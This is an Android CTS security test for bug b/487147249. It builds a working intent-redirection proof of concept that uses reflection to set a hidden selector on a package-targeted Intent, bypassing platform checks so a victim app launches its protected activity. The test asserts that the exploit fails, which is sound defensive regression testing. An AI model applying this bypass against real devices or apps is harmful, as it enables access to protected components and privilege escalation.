/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
 package android.security.cts.bug_487147249_malicious;

import static org.junit.Assert.assertFalse;
import static org.junit.Assume.assumeNoException;

import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;

import androidx.test.core.app.ApplicationProvider;
import androidx.test.runner.AndroidJUnit4;

import org.junit.Test;
import org.junit.runner.RunWith;

import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

@RunWith(AndroidJUnit4.class)
public class DeviceTest {
    private static final String VICTIM_PACKAGE = "android.security.cts.bug_487147249_victim";
    private static final String MALICIOUS_PACKAGE = "android.security.cts.bug_487147249_malicious";
    private static final String ACTION_EXPLOIT_SUCCESS = "android.security.cts.bug_487147249.EXPLOIT_SUCCESS";

    @Test
    public void testExploit() throws Exception {
        Context context = ApplicationProvider.getApplicationContext();
        CountDownLatch latch = new CountDownLatch(1);

        BroadcastReceiver receiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                if (ACTION_EXPLOIT_SUCCESS.equals(intent.getAction())) {
                    latch.countDown();
                }
            }
        };

        context.registerReceiver(receiver, new IntentFilter(ACTION_EXPLOIT_SUCCESS), Context.RECEIVER_EXPORTED);

        try {
            // 1. Nested intent: the intent that VulnerableActivity will start, pointing to ProtectedActivity
            Intent nestedIntent = new Intent();
            nestedIntent.setComponent(new ComponentName(VICTIM_PACKAGE, VICTIM_PACKAGE + ".ProtectedActivity"));

            // 2. Selector for top intent: directs to the vulnerable activity
            Intent selectorIntent = new Intent();
            selectorIntent.setComponent(new ComponentName(VICTIM_PACKAGE, VICTIM_PACKAGE + ".VulnerableActivity"));

            // 3. Top intent: bypasses creator token checks because mPackage matches caller
            Intent topIntent = new Intent();
            topIntent.setPackage(MALICIOUS_PACKAGE);

            try {
                // Bypass the setPackage/setSelector mutuality check via reflection
                java.lang.reflect.Field selectorField = Intent.class.getDeclaredField("mSelector");
                selectorField.setAccessible(true);
                selectorField.set(topIntent, selectorIntent);
            } catch (Exception e) {
                assumeNoException("Failed to setup exploit intent via reflection", e);
            }

            topIntent.putExtra("forward_intent", nestedIntent);
            topIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

            context.startActivity(topIntent);

            boolean exploitSucceeded = latch.await(3, TimeUnit.SECONDS);

            assertFalse("Device is vulnerable to b/487147249! intent redirection via selector bypassed system protections.", exploitSucceeded);

        } finally {
            context.unregisterReceiver(receiver);
        }
    }
}
